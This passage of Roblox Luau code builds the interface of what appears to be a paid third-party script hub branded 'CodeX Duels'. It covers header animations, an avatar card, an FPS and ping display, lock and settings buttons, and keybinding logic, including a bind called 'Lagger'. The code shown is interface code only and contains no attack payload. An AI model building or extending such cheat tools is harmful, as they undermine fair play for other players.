                    TweenService:Create(shadow,rise,{Rotation=baseRotation+190,Position=UDim2.new(pos.X.Scale,pos.X.Offset+3,pos.Y.Scale,pos.Y.Offset+4),BackgroundTransparency=.76}):Play()
                    TweenService:Create(dieScale,rise,{Scale=1.14}):Play()
                    TweenService:Create(dieGrad,rise,{Offset=Vector2.new(.38,0),Rotation=120}):Play()
                    TweenService:Create(shine,rise,{Position=UDim2.new(1,-5,0,2),BackgroundTransparency=.18}):Play()
                    task.wait(.2)
                    TweenService:Create(die,land,{Rotation=baseRotation+360,Position=pos}):Play()
                    TweenService:Create(depth,land,{Rotation=baseRotation+360,Position=UDim2.new(pos.X.Scale,pos.X.Offset+1,pos.Y.Scale,pos.Y.Offset+2)}):Play()
                    TweenService:Create(shadow,land,{Rotation=baseRotation+360,Position=UDim2.new(pos.X.Scale,pos.X.Offset+2,pos.Y.Scale,pos.Y.Offset+3),BackgroundTransparency=.58}):Play()
                    TweenService:Create(dieScale,land,{Scale=1}):Play()
                    TweenService:Create(dieGrad,land,{Offset=Vector2.new(-.1,0),Rotation=35}):Play()
                    TweenService:Create(shine,land,{Position=UDim2.new(0,2,0,2),BackgroundTransparency=.5}):Play()
                    task.wait(.34)
                    die.Rotation=baseRotation; depth.Rotation=baseRotation; shadow.Rotation=baseRotation
                    task.wait(1.46)
                end
            end)
            table.insert(_themeExtRefs,{callback=function(thm)
                pcall(function() dieStroke.Color=thm.accentDark end)
            end})
            return die
            end

            local mark=Instance.new("Frame",HF)
            mark.Size=UDim2.new(0,size,0,size); mark.Position=pos
            mark.BackgroundColor3=Color3.fromRGB(10,12,20); mark.BorderSizePixel=0
            mark.Rotation=45; mark.ZIndex=5; guiCorner(mark,math.max(4,math.floor(size*.22)))
            local markStroke=guiStroke(mark,_ACC.accent,1.2)
            local markGrad=Instance.new("UIGradient",mark)
            markGrad.Color=ColorSequence.new({
                ColorSequenceKeypoint.new(0,Color3.fromRGB(8,10,18)),
                ColorSequenceKeypoint.new(.5,Color3.fromRGB(42,46,76)),
                ColorSequenceKeypoint.new(1,Color3.fromRGB(8,10,18))
            })
            markGrad.Rotation=35
            local v=Instance.new("TextLabel",mark)
            v.Size=UDim2.fromScale(1,1); v.BackgroundTransparency=1; v.Rotation=-45
            v.Text=""; v.TextColor3=_ACC.accent; v.Font=Enum.Font.GothamBlack
            v.TextScaled=true; v.TextStrokeColor3=Color3.fromRGB(0,0,0); v.TextStrokeTransparency=.3; v.ZIndex=6
            local two=Instance.new("TextLabel",mark)
            two.Size=UDim2.fromScale(.42,.42); two.Position=UDim2.fromScale(.61,.59)
            two.BackgroundTransparency=1; two.Rotation=-45; two.Text="2"
            two.TextColor3=C.text; two.Font=Enum.Font.GothamBlack; two.TextScaled=true; two.ZIndex=7
            table.insert(_themeExtRefs,{callback=function(thm)
                pcall(function() markStroke.Color=thm.accent; v.TextColor3=thm.accent end)
            end})
            return mark
        end
    end

    
    local ML=Instance.new("TextLabel")
    ML.AnchorPoint=Vector2.new(.5,0); ML.Position=UDim2.new(.5,0,0,DEVICE_IS_MOBILE and 42 or 53); ML.Size=UDim2.new(0,DEVICE_IS_MOBILE and 220 or 280,0,DEVICE_IS_MOBILE and 14 or 18); ML.BackgroundTransparency=1
    ML.Text="discord.gg/CodeXDuels"; ML.TextColor3=C.textDim; ML.TextSize=DEVICE_IS_MOBILE and 11 or 14; ML.Font=Enum.Font.GothamBold
    ML.TextXAlignment=Enum.TextXAlignment.Center; ML.Parent=HF; ML.ZIndex=3; ML.Visible=false

    -- Compact circular local-player face card on the left of the header.
    local headerAvatarSize=DEVICE_IS_MOBILE and 44 or 52
    local headerAvatarRing=Instance.new("Frame",HF)
    headerAvatarRing.Name="HeaderPlayerFaceCard"
    headerAvatarRing.Size=UDim2.fromOffset(headerAvatarSize,headerAvatarSize)
    headerAvatarRing.Position=UDim2.new(0,14,.5,-math.floor(headerAvatarSize/2))
    headerAvatarRing.BackgroundColor3=_ACC.accentBg
    headerAvatarRing.BackgroundTransparency=.08
    headerAvatarRing.BorderSizePixel=0
    headerAvatarRing.ZIndex=8
    headerAvatarRing.Visible=false
    guiCorner(headerAvatarRing,headerAvatarSize/2)
    local headerAvatarStroke=guiStroke(headerAvatarRing,_ACC.accent,2)
    headerAvatarStroke.Transparency=.12

    local headerAvatar=Instance.new("ImageLabel",headerAvatarRing)
    headerAvatar.Size=UDim2.new(1,-6,1,-6)
    headerAvatar.Position=UDim2.fromOffset(3,3)
    headerAvatar.BackgroundColor3=Color3.fromRGB(8,8,12)
    headerAvatar.BorderSizePixel=0
    headerAvatar.Image=""
    headerAvatar.ScaleType=Enum.ScaleType.Crop
    headerAvatar.ZIndex=9
    guiCorner(headerAvatar,(headerAvatarSize-6)/2)

    local headerOnlineDot=Instance.new("Frame",headerAvatarRing)
    headerOnlineDot.Size=UDim2.fromOffset(DEVICE_IS_MOBILE and 9 or 10,DEVICE_IS_MOBILE and 9 or 10)
    headerOnlineDot.AnchorPoint=Vector2.new(.5,.5)
    headerOnlineDot.Position=UDim2.new(.82,0,.82,0)
    headerOnlineDot.BackgroundColor3=Color3.fromRGB(80,225,120)
    headerOnlineDot.BorderSizePixel=0
    headerOnlineDot.ZIndex=10
    guiCorner(headerOnlineDot,6)
    local headerOnlineStroke=guiStroke(headerOnlineDot,Color3.fromRGB(8,8,12),2)
    headerOnlineStroke.Transparency=0

    task.spawn(function()
        local ok,thumb=pcall(function()
            return Players:GetUserThumbnailAsync(LP.UserId,Enum.ThumbnailType.HeadShot,Enum.ThumbnailSize.Size150x150)
        end)
        if ok and headerAvatar and headerAvatar.Parent then headerAvatar.Image=thumb end
    end)
    table.insert(_themeExtRefs,{callback=function(thm)
        pcall(function()
            headerAvatarRing.BackgroundColor3=thm.accentBg
            headerAvatarStroke.Color=thm.accent
            -- Status is intentionally fixed green; only the surrounding ring follows the theme.
            headerOnlineDot.BackgroundColor3=Color3.fromRGB(80,225,120)
        end)
    end})
    local headerBuyerBadge=Instance.new("Frame",HF)
    headerBuyerBadge.Name="CodeXBuyer"
    headerBuyerBadge.Size=UDim2.fromOffset(DEVICE_IS_MOBILE and 52 or 58,DEVICE_IS_MOBILE and 12 or 14)
    headerBuyerBadge.Position=UDim2.fromOffset(DEVICE_IS_MOBILE and 10 or 11,DEVICE_IS_MOBILE and 60 or 75)
    headerBuyerBadge.BackgroundColor3=Color3.fromRGB(3,3,4)
    headerBuyerBadge.BackgroundTransparency=.03
    headerBuyerBadge.BorderSizePixel=0
    headerBuyerBadge.ZIndex=11
    headerBuyerBadge.Visible=false
    guiCorner(headerBuyerBadge,5)
    local headerBuyerStroke=guiStroke(headerBuyerBadge,Color3.fromRGB(240,240,244),1)
    headerBuyerStroke.Transparency=.18
    local headerBuyerText=Instance.new("TextLabel",headerBuyerBadge)
    headerBuyerText.Size=UDim2.fromScale(1,1)
    headerBuyerText.BackgroundTransparency=1
    headerBuyerText.Text="CodeX Buyer"
    headerBuyerText.TextColor3=Color3.fromRGB(250,250,252)
    headerBuyerText.Font=Enum.Font.GothamBold
    headerBuyerText.TextSize=DEVICE_IS_MOBILE and 6 or 7
    headerBuyerText.TextXAlignment=Enum.TextXAlignment.Center
    headerBuyerText.ZIndex=12

    -- Expose the finished shell/header now and yield once so Roblox can render
    -- it while the larger settings/content tree continues building below.
    guiReady=true
    task.wait()

    local lavaGradML = Instance.new("UIGradient", ML)
    lavaGradML.Color=_accentGrad(0)
    lavaGradML.Transparency=NumberSequence.new(0)
    lavaGradML.Rotation=0

    task.spawn(function()
        while ML and ML.Parent do
            local now=tick()
            lavaGradML.Offset=Vector2.new(math.sin(now*.65)*.55,0)
            lavaGradML.Rotation=0
            lavaGradML.Color=_gAccentGrad(now)
            task.wait(0.03)
        end
    end)


    
    local hFpsLbl=Instance.new("TextLabel")
    hFpsLbl.Size=UDim2.new(0,175,0,13); hFpsLbl.Position=UDim2.new(0,14,0,48)
    hFpsLbl.BackgroundTransparency=1; hFpsLbl.Text=""; hFpsLbl.Visible=false
    hFpsLbl.TextColor3=Color3.fromRGB(160,160,160); hFpsLbl.Font=Enum.Font.GothamBold
    hFpsLbl.TextSize=9; hFpsLbl.TextXAlignment=Enum.TextXAlignment.Left
    hFpsLbl.ZIndex=3; hFpsLbl.Parent=HF
    do
        local RING_SZ=20; local ring={}; for i=1,RING_SZ do ring[i]=1/60 end
        local ridx=1; local rsum=RING_SZ/60; local cpng=0
        task.spawn(function()
            while hFpsLbl and hFpsLbl.Parent do
                pcall(function() cpng=math.floor(Players.LocalPlayer:GetNetworkPing()*1000) end)
                task.wait(0.5)
            end
        end)
        RunService.RenderStepped:Connect(function(dt)
            rsum=rsum-ring[ridx]+dt; ring[ridx]=dt; ridx=ridx%RING_SZ+1
            local fps=math.floor(1/math.max(rsum/RING_SZ,0.001))
            _perfFps=fps; _perfPing=cpng
            local fc; if fps>=55 then fc=Color3.fromRGB(140,200,80) elseif fps>=30 then fc=Color3.fromRGB(220,200,50) else fc=Color3.fromRGB(210,90,60) end
            local pc; if cpng<80 then pc=Color3.fromRGB(140,200,80) elseif cpng<150 then pc=Color3.fromRGB(220,200,50) else pc=Color3.fromRGB(210,90,60) end
            if hFpsLbl and hFpsLbl.Parent then
                hFpsLbl.Text="FPS: "..tostring(fps).." | PING: "..tostring(cpng).."ms"
                
                
                local worstR=math.min(fc.R,pc.R); local worstG=math.min(fc.G,pc.G); local worstB=math.min(fc.B,pc.B)
                hFpsLbl.TextColor3=Color3.fromRGB(math.max(worstR*255,0),math.max(worstG*255,0),math.max(worstB*255,0))
            end
        end)
    end

    
    local CloseBtn=Instance.new("TextButton")
    CloseBtn.Size=UDim2.new(0,28,0,28); CloseBtn.Position=UDim2.new(1,-40,0,8)
    CloseBtn.BackgroundColor3=Color3.fromRGB(11,11,17); CloseBtn.BackgroundTransparency=.25; CloseBtn.BorderSizePixel=0
    CloseBtn.Text="—"; CloseBtn.TextColor3=Color3.fromRGB(245,246,250); CloseBtn.Font=Enum.Font.GothamBlack; CloseBtn.TextSize=16
    CloseBtn.ZIndex=5; CloseBtn.Parent=HF
    guiCorner(CloseBtn,7); local closeStroke=guiStroke(CloseBtn,Color3.fromRGB(230,232,240),1);closeStroke.Transparency=.58
    local minLabel=Instance.new("TextLabel",HF)
    minLabel.Size=UDim2.fromOffset(30,16);minLabel.Position=UDim2.new(1,-74,0,14)
    minLabel.BackgroundTransparency=1;minLabel.Text="MIN"
    minLabel.TextColor3=Color3.fromRGB(255,255,255);minLabel.Font=Enum.Font.GothamBlack;minLabel.TextSize=8
    minLabel.TextXAlignment=Enum.TextXAlignment.Right;minLabel.ZIndex=5
    CloseBtn.MouseEnter:Connect(function()
        tw(CloseBtn,{BackgroundColor3=_ACC.accentBg,TextColor3=Color3.fromRGB(255,255,255),BackgroundTransparency=.08})
        tw(minLabel,{TextColor3=Color3.fromRGB(255,255,255)})
    end)
    CloseBtn.MouseLeave:Connect(function()
        tw(CloseBtn,{BackgroundColor3=Color3.fromRGB(11,11,17),TextColor3=Color3.fromRGB(245,246,250),BackgroundTransparency=.25})
        tw(minLabel,{TextColor3=Color3.fromRGB(255,255,255)})
    end)

    local LockBtn=Instance.new("TextButton",HF)
    LockBtn.Name="GuiLockButton";LockBtn.Size=UDim2.fromOffset(28,28);LockBtn.Position=UDim2.new(1,-40,0,40)
    LockBtn.BackgroundColor3=Color3.fromRGB(11,11,17);LockBtn.BackgroundTransparency=.25
    LockBtn.BorderSizePixel=0;LockBtn.Text="";LockBtn.AutoButtonColor=false;LockBtn.ZIndex=6;guiCorner(LockBtn,7)
    local lockStroke=guiStroke(LockBtn,Color3.fromRGB(230,232,240),1);lockStroke.Transparency=.58
    local lockBody=Instance.new("Frame",LockBtn)
    lockBody.Size=UDim2.fromOffset(14,10);lockBody.Position=UDim2.fromOffset(7,12)
    lockBody.BackgroundColor3=Color3.fromRGB(245,246,250);lockBody.BorderSizePixel=0;lockBody.ZIndex=9;guiCorner(lockBody,3)
    local lockShackle=Instance.new("Frame",LockBtn)
    lockShackle.Size=UDim2.fromOffset(10,10);lockShackle.Position=UDim2.fromOffset(9,5)
    lockShackle.BackgroundColor3=Color3.fromRGB(245,246,250);lockShackle.BorderSizePixel=0;lockShackle.ZIndex=7;guiCorner(lockShackle,6)
    local lockShackleCutout=Instance.new("Frame",lockShackle)
    lockShackleCutout.Size=UDim2.fromOffset(6,8);lockShackleCutout.Position=UDim2.fromOffset(2,3)
    lockShackleCutout.BackgroundColor3=Color3.fromRGB(11,11,17);lockShackleCutout.BorderSizePixel=0;lockShackleCutout.ZIndex=8;guiCorner(lockShackleCutout,4)
    local keyhole=Instance.new("Frame",lockBody)
    keyhole.Size=UDim2.fromOffset(3,4);keyhole.Position=UDim2.new(.5,-1,0,3)
    keyhole.BackgroundColor3=Color3.fromRGB(11,11,17);keyhole.BorderSizePixel=0;keyhole.ZIndex=10;guiCorner(keyhole,2)
    local function refreshGuiLock()
        local color=guiLocked and _ACC.accent or Color3.fromRGB(245,246,250)
        lockBody.BackgroundColor3=color;lockShackle.BackgroundColor3=color
        LockBtn.BackgroundTransparency=guiLocked and .06 or .25
        lockStroke.Transparency=guiLocked and .25 or .58
        if _GACC.lockGuiVisual then _GACC.lockGuiVisual(guiLocked) end
    end
    LockBtn.MouseButton1Click:Connect(function()
        guiLocked=not guiLocked;refreshGuiLock();saveConfig()
    end)
    _GACC.refreshGuiLock=refreshGuiLock
    refreshGuiLock()

    local SettingsButton=Instance.new("TextButton")
    SettingsButton.Name="SettingsButton"
    -- Keep it in the scaled header coordinate space, directly under the
    -- minimize button.  A direct Outer child ignores Inner's UIScale and
    -- makes the control drift outside the window.
    SettingsButton.Size=UDim2.fromOffset(36,36)
    SettingsButton.Position=UDim2.new(1,-44,0,44)
    SettingsButton.BackgroundColor3=Color3.fromRGB(13,15,23)
    SettingsButton.BorderSizePixel=0
    SettingsButton.Text=""
    SettingsButton.Active=true
    SettingsButton.AutoButtonColor=false
    SettingsButton.Visible=true
    SettingsButton.Font=Enum.Font.GothamBold
    SettingsButton.TextSize=17
    SettingsButton.ZIndex=20
    SettingsButton.Parent=HF
    local settingsLabel=Instance.new("TextLabel",HF)
    settingsLabel.Size=UDim2.fromOffset(34,16);settingsLabel.Position=UDim2.new(1,-82,0,54)
    settingsLabel.BackgroundTransparency=1;settingsLabel.Text="SETT"
    settingsLabel.TextColor3=C.textMuted;settingsLabel.Font=Enum.Font.GothamBlack;settingsLabel.TextSize=8
    settingsLabel.TextXAlignment=Enum.TextXAlignment.Right;settingsLabel.ZIndex=20
    -- Settings now lives in the main right-hand tab rail.
    SettingsButton.Visible=false
    settingsLabel.Visible=false
    -- Make the settings control unmistakably circular instead of another
    -- small rectangular header button.
    guiCorner(SettingsButton,18)
    -- Draw the gear instead of relying on a font glyph, which is missing on
    -- some Roblox clients and made the settings button look blank.
    local gearIcon=Instance.new("Frame",SettingsButton)
    gearIcon.Size=UDim2.fromOffset(20,20)
    gearIcon.AnchorPoint=Vector2.new(.5,.5)
    gearIcon.Position=UDim2.fromScale(.5,.5)
    -- The container stays transparent; a solid rounded container makes the
    -- symbol read as a plain circle instead of a gear.
    gearIcon.BackgroundTransparency=1
    gearIcon.BorderSizePixel=0
    gearIcon.ZIndex=21
    guiCorner(gearIcon,9)
    local gearTeeth={}
    for i=1,8 do
        local tooth=Instance.new("Frame",gearIcon)
        tooth.Size=UDim2.fromOffset(5,14)
        tooth.AnchorPoint=Vector2.new(.5,.5)
        tooth.Position=UDim2.fromScale(.5,.5)
        tooth.Rotation=(i-1)*45
        tooth.BackgroundColor3=_ACC.accent
        tooth.BorderSizePixel=0
        tooth.ZIndex=21
        guiCorner(tooth,1)
        table.insert(gearTeeth,tooth)
    end
    local gearRing=Instance.new("Frame",gearIcon)
    gearRing.Size=UDim2.fromOffset(13,13)
    gearRing.AnchorPoint=Vector2.new(.5,.5)
    gearRing.Position=UDim2.fromScale(.5,.5)
    gearRing.BackgroundColor3=_ACC.accent
    gearRing.BorderSizePixel=0
    gearRing.ZIndex=21
    guiCorner(gearRing,6)
    local gearCore=Instance.new("Frame",gearIcon)
    gearCore.Size=UDim2.fromOffset(7,7)
    gearCore.AnchorPoint=Vector2.new(.5,.5)
    gearCore.Position=UDim2.fromScale(.5,.5)
    gearCore.BackgroundColor3=C.bgDark
    gearCore.BorderSizePixel=0
    gearCore.ZIndex=22
    guiCorner(gearCore,4)
    local settingsButtonStroke=guiStroke(SettingsButton,_ACC.accentDark,1.4)
    settingsButtonStroke.ZIndex=21
    SettingsButton.MouseEnter:Connect(function()
        tw(SettingsButton,{BackgroundColor3=_ACC.accentBg,TextColor3=_ACC.accent})
        tw(settingsLabel,{TextColor3=_ACC.accent})
    end)
    SettingsButton.MouseLeave:Connect(function()
        tw(SettingsButton,{BackgroundColor3=C.bgDark,TextColor3=_ACC.accent})
        tw(settingsLabel,{TextColor3=C.textMuted})
    end)
    SettingsButton.MouseButton1Click:Connect(function()
        if SettingsPanelRef then
            SettingsPanelRef.Visible=not SettingsPanelRef.Visible
        end
    end)
    table.insert(_themeExtRefs,{callback=function(thm)
        pcall(function()
            for _,tooth in ipairs(gearTeeth) do tooth.BackgroundColor3=thm.accent end
            gearRing.BackgroundColor3=thm.accent
            settingsButtonStroke.Color=thm.accentDark
        end)
    end})

    
    local MiniBtn=Instance.new("ImageButton")
    MiniBtn.Name="CodeXCustomImagePill"
    MiniBtn.Size=UDim2.new(0,196,0,52); MiniBtn.Position=UDim2.new(0,20,0,100)
    MiniBtn.BackgroundColor3=C.bgDark; MiniBtn.BorderSizePixel=0
    MiniBtn.Image="rbxassetid://75031686180536";MiniBtn.ImageColor3=Color3.fromRGB(255,255,255)
    MiniBtn.ImageTransparency=0;MiniBtn.ScaleType=Enum.ScaleType.Fit;MiniBtn.AutoButtonColor=false
    MiniBtn.ZIndex=20; MiniBtn.Visible=false; MiniBtn.Parent=GuiRefs.hub
    guiCorner(MiniBtn,10); guiStroke(MiniBtn,Color3.fromRGB(70,70,76),1.2)
    makeDraggable_cyber(MiniBtn, MiniBtn)
    MiniBtn.MouseEnter:Connect(function() 
        tw(MiniBtn,{BackgroundColor3=Color3.fromRGB(22,22,22)})
        tw(MiniBtn,{BackgroundTransparency=0.1})
    end)
    MiniBtn.MouseLeave:Connect(function() 
        tw(MiniBtn,{BackgroundColor3=C.bgDark})
        tw(MiniBtn,{BackgroundTransparency=0})
    end)
    local function showGui()
        MiniBtn.Visible=false; Outer.Visible=true
        Outer.Position=UDim2.new(0,-GUI_WIDTH-30,0,80)
        TweenService:Create(Outer,TweenInfo.new(0.38,Enum.EasingStyle.Quint,Enum.EasingDirection.Out),{Position=UDim2.new(0,20,0,80)}):Play()
    end
    local function hideGui()
        TweenService:Create(Outer,TweenInfo.new(0.28,Enum.EasingStyle.Quint,Enum.EasingDirection.In),{Position=UDim2.new(0,-GUI_WIDTH-40,0,80)}):Play()
        task.delay(0.3,function() Outer.Visible=false; MiniBtn.Visible=true end)
    end
    CloseBtn.MouseButton1Click:Connect(hideGui)
    MiniBtn.MouseButton1Click:Connect(showGui)

    end 

    -- Thin header separator only; the old tinted header plate remains hidden.
    do local HSep=Instance.new("Frame")
    HSep.Position=UDim2.new(0,0,0,HEADER_H); HSep.Size=UDim2.new(1,0,0,1); HSep.BorderSizePixel=0
    HSep.BackgroundColor3=_ACC.accentDark; HSep.BackgroundTransparency=.35
    HSep.Parent=Inner; HSep.ZIndex=4; HSep.Visible=false
    local hSepGrad=Instance.new("UIGradient",HSep)
    hSepGrad.Transparency=NumberSequence.new({
        NumberSequenceKeypoint.new(0,1),
        NumberSequenceKeypoint.new(.10,.15),
        NumberSequenceKeypoint.new(.90,.15),
        NumberSequenceKeypoint.new(1,1),
    })
    table.insert(_themeExtRefs,{callback=function(thm)
        pcall(function() HSep.BackgroundColor3=thm.accentDark end)
    end})
    end

    local CF=Instance.new("ScrollingFrame")
    CF.Name="ContentFrame"; CF.Size=UDim2.new(1,-20,1,-(HEADER_H+14)); CF.Position=UDim2.new(0,10,0,HEADER_H+5)
    CF.BackgroundTransparency=1; CF.BorderSizePixel=0; CF.ScrollBarThickness=0; CF.ScrollBarImageColor3=C.blue; CF.ZIndex=3
    table.insert(_themeScrollbars,CF)
    CF.CanvasSize=UDim2.new(0,0,0,0); CF.AutomaticCanvasSize=Enum.AutomaticSize.Y
    CF.ScrollingDirection=Enum.ScrollingDirection.Y; CF.ScrollingEnabled=true; CF.Active=true
    CF.ElasticBehavior=Enum.ElasticBehavior.Never; CF.Parent=Inner; GuiRefs.contentFrame=CF
    local discordFooter=Instance.new("TextLabel",Inner)
    discordFooter.Name="DiscordFooter"
    discordFooter.Size=UDim2.new(1,-139,0,20);discordFooter.Position=UDim2.new(0,10,1,-23)
    discordFooter.BackgroundTransparency=1;discordFooter.Text="discord.gg/CodeXDuels"
    discordFooter.TextColor3=C.textDim;discordFooter.Font=Enum.Font.GothamBold
    discordFooter.TextSize=14;discordFooter.TextXAlignment=Enum.TextXAlignment.Center
    discordFooter.ZIndex=7
    local discordFooterLine=Instance.new("Frame",Inner)
    discordFooterLine.Name="DiscordFooterLine"
    discordFooterLine.Size=UDim2.new(1,-159,0,1);discordFooterLine.Position=UDim2.new(0,20,1,-27)
    discordFooterLine.BackgroundColor3=_ACC.accentDark
    discordFooterLine.BackgroundTransparency=.35;discordFooterLine.BorderSizePixel=0
    discordFooterLine.ZIndex=7
    local discordLineFade=Instance.new("UIGradient",discordFooterLine)
    discordLineFade.Transparency=NumberSequence.new({
        NumberSequenceKeypoint.new(0,1),
        NumberSequenceKeypoint.new(.18,.15),
        NumberSequenceKeypoint.new(.82,.15),
        NumberSequenceKeypoint.new(1,1)
    })
    table.insert(_themeExtRefs,{callback=function(thm)
        pcall(function() discordFooterLine.BackgroundColor3=thm.accentDark end)
    end})
    local discordFooterGrad=Instance.new("UIGradient",discordFooter)
    discordFooterGrad.Color=_gAccentGrad(0)
    task.spawn(function()
        while discordFooter and discordFooter.Parent do
            local now=tick()
            discordFooterGrad.Offset=Vector2.new(math.sin(now*.65)*.55,0)
            discordFooterGrad.Color=_gAccentGrad(now)
            task.wait(.04)
        end
    end)
    local scrollTrack=Instance.new("Frame",Inner)
    scrollTrack.Size=UDim2.new(0,2,1,-(HEADER_H+22)); scrollTrack.Position=UDim2.new(1,-5,0,HEADER_H+9)
    scrollTrack.BackgroundColor3=Color3.fromRGB(28,29,38); scrollTrack.BackgroundTransparency=0.2
    scrollTrack.BorderSizePixel=0; scrollTrack.ZIndex=8; guiCorner(scrollTrack,2)
    local scrollFill=Instance.new("Frame",scrollTrack)
    scrollFill.Size=UDim2.new(1,0,0.15,0); scrollFill.BackgroundColor3=_ACC.accent
    scrollFill.BackgroundTransparency=0.1; scrollFill.BorderSizePixel=0; scrollFill.ZIndex=9; guiCorner(scrollFill,2)
    local function updateScrollRail()
        local total=CF.AbsoluteCanvasSize.Y
        local visible=CF.AbsoluteWindowSize.Y
        local ratio=math.clamp(visible/math.max(total,1),0.08,1)
        local progress=math.clamp(CF.CanvasPosition.Y/math.max(total-visible,1),0,1)
        scrollFill.Size=UDim2.new(1,0,ratio,0)
        scrollFill.Position=UDim2.new(0,0,progress*(1-ratio),0)
        -- In the supplied right-tab layout there is deliberately no vertical
        -- line between the option slots and the tab rail.
        scrollTrack.Visible=total>visible+2 and tabsLayout~="SIDEBAR"
    end
    CF:GetPropertyChangedSignal("CanvasPosition"):Connect(updateScrollRail)
    CF:GetPropertyChangedSignal("AbsoluteCanvasSize"):Connect(updateScrollRail)
    CF:GetPropertyChangedSignal("AbsoluteWindowSize"):Connect(updateScrollRail)
    table.insert(_themeExtRefs,{callback=function(thm) pcall(function() scrollFill.BackgroundColor3=thm.accent end) end})
    task.defer(updateScrollRail)
    do
    local CLay=Instance.new("UIListLayout"); CLay.SortOrder=Enum.SortOrder.LayoutOrder; CLay.Padding=UDim.new(0,6); CLay.Parent=CF
    local CPad=Instance.new("UIPadding"); CPad.PaddingLeft=UDim.new(0,0); CPad.PaddingRight=UDim.new(0,0)
    CPad.PaddingTop=UDim.new(0,10); CPad.PaddingBottom=UDim.new(0,10); CPad.Parent=CF
    refreshContentCanvas=function()
        task.defer(function()
            if not CF.Parent then return end
            local contentHeight=CLay.AbsoluteContentSize.Y
            local windowHeight=CF.AbsoluteWindowSize.Y
            CF.CanvasSize=UDim2.new(0,0,0,math.max(contentHeight+72,windowHeight))
            updateScrollRail()
        end)
    end
    CLay:GetPropertyChangedSignal("AbsoluteContentSize"):Connect(refreshContentCanvas)
    CF:GetPropertyChangedSignal("AbsoluteWindowSize"):Connect(refreshContentCanvas)
    refreshContentCanvas()
    end 

    
    
    local SidebarDiv=Instance.new("Frame",Inner)
    SidebarDiv.Name="SidebarDiv"
    SidebarDiv.Size=UDim2.new(0,1,1,-(HEADER_H+15)); SidebarDiv.Position=UDim2.new(0,119,0,HEADER_H+15)
    SidebarDiv.BackgroundColor3=Color3.fromRGB(32,34,46); SidebarDiv.BackgroundTransparency=0
    SidebarDiv.BorderSizePixel=0; SidebarDiv.ZIndex=3; SidebarDiv.Visible=false
    local TabRail=Instance.new("Frame",Inner)
    TabRail.Name="TabRail"
    TabRail.Size=UDim2.new(0,119,1,-(HEADER_H+15)); TabRail.Position=UDim2.new(0,0,0,HEADER_H+15)
    TabRail.BackgroundColor3=Color3.fromRGB(4,4,8); TabRail.BackgroundTransparency=0.22
    TabRail.BorderSizePixel=0; TabRail.ZIndex=3; TabRail.ClipsDescendants=true; TabRail.Visible=false
    local railPadding=Instance.new("UIPadding",TabRail)
    railPadding.PaddingTop=UDim.new(0,0);railPadding.PaddingBottom=UDim.new(0,0)
    do local railG=Instance.new("UIGradient",TabRail)
    railG.Color=ColorSequence.new({ColorSequenceKeypoint.new(0,Color3.fromRGB(12,12,18)),ColorSequenceKeypoint.new(1,Color3.fromRGB(3,3,6))})
    railG.Rotation=90 end
    do
        local rLay=Instance.new("UIListLayout",TabRail)
        rLay.FillDirection=Enum.FillDirection.Vertical
        rLay.SortOrder=Enum.SortOrder.LayoutOrder
        rLay.HorizontalAlignment=Enum.HorizontalAlignment.Center
        rLay.Padding=UDim.new(0,4)
        rLay.VerticalAlignment=Enum.VerticalAlignment.Top
        rLay.Padding=UDim.new(0,4)
    end

    
    local KeyListen={cb=nil,label=nil,active=false,acceptType=nil,oldText=nil,startedAt=0}
    local KEY_ALIASES={
        ButtonA="A",ButtonB="B",ButtonX="X",ButtonY="Y",ButtonR1="RB",ButtonR2="RT",ButtonL1="LB",ButtonL2="LT",
        DPadUp="D↑",DPadDown="D↓",DPadLeft="D←",DPadRight="D→",ButtonStart="▶",ButtonSelect="◀",
        LeftShift="LShift",RightShift="RShift",LeftControl="LCtrl",RightControl="RCtrl",LeftAlt="LAlt",RightAlt="RAlt",
        LeftSuper="LSuper",RightSuper="RSuper",Return="Enter",BackSpace="Backspace",Tab="Tab",CapsLock="CapsLock",
        Escape="Esc",Space="Space",PageUp="PgUp",PageDown="PgDn",End="End",Home="Home",Insert="Ins",Delete="Del",
        Up="↑",Down="↓",Left="←",Right="→",F1="F1",F2="F2",F3="F3",F4="F4",F5="F5",F6="F6",F7="F7",F8="F8",
        F9="F9",F10="F10",F11="F11",F12="F12",Print="PrtScn",ScrollLock="ScrLk",Pause="Pause",
        Minus="-",Equals="=",LeftBracket="[",RightBracket="]",BackSlash="\\",Semicolon=";",Quote="'",
        Comma=",",Period=".",Slash="/",Backquote="`"
    }
    local function prettyKey(kc) return kc and (KEY_ALIASES[kc.Name] or kc.Name) or "NONE" end
    local bindLabelRefs=setmetatable({}, {__mode="k"})
    local function setExclusiveBind(keyMap,action,keyCode)
        -- A physical button may only own one action.  Previously a newly
        -- assigned bind could collide with an earlier default (for example
        -- L1 Carry Mode before an L1 Lagger bind) and the input dispatcher
        -- would always execute that earlier hard-coded branch.
        local labels=bindLabelRefs[keyMap]
        for other,bound in pairs(keyMap) do
            if other~=action and bound==keyCode then
                keyMap[other]=nil
                if CodeXKeybinds[other] then
                    if keyMap==Keys then CodeXKeybinds[other].kb=nil else CodeXKeybinds[other].gp=nil end
                end
                local label=labels and labels[other]
                if label and label.Parent then label.Text="NONE" end
            end
        end
        keyMap[action]=keyCode
        CodeXKeybinds[action]=CodeXKeybinds[action] or {kb=nil,gp=nil}
        if keyMap==Keys then CodeXKeybinds[action].kb=keyCode else CodeXKeybinds[action].gp=keyCode end
        local label=labels and labels[action]
        if label and label.Parent then label.Text=prettyKey(keyCode) end
        saveConfig()
    end
    local function clearExclusiveBind(keyMap,action)
        -- `NONE` is a real saved, non-matching bind—not merely a label.  It
        -- makes the action a dud until the player explicitly assigns a new
        -- keyboard/controller key.
        keyMap[action]=nil
        CodeXKeybinds[action]=CodeXKeybinds[action] or {kb=nil,gp=nil}
        if keyMap==Keys then CodeXKeybinds[action].kb=nil else CodeXKeybinds[action].gp=nil end
        local labels=bindLabelRefs[keyMap]
        local label=labels and labels[action]
        if label and label.Parent then label.Text="NONE" end
        saveConfig()
    end
    local function cancelKL()
        local label,oldText=KeyListen.label,KeyListen.oldText
        if label and label.Parent then
            if oldText then label.Text=oldText end
            label.BackgroundColor3=C.blue;label.BackgroundTransparency=0.5
        end
        KeyListen.cb=nil;KeyListen.label=nil;KeyListen.active=false;KeyListen.acceptType=nil;KeyListen.oldText=nil;KeyListen.startedAt=0;_anyKeyListening=false
    end
    local function startKL(lbl,onSet,acceptType)
        -- This follows CodeXCC's capture flow: Escape restores the old
        -- bind, non-bindable inputs are ignored, and the opening gamepad press
        -- is debounced before it can capture itself.
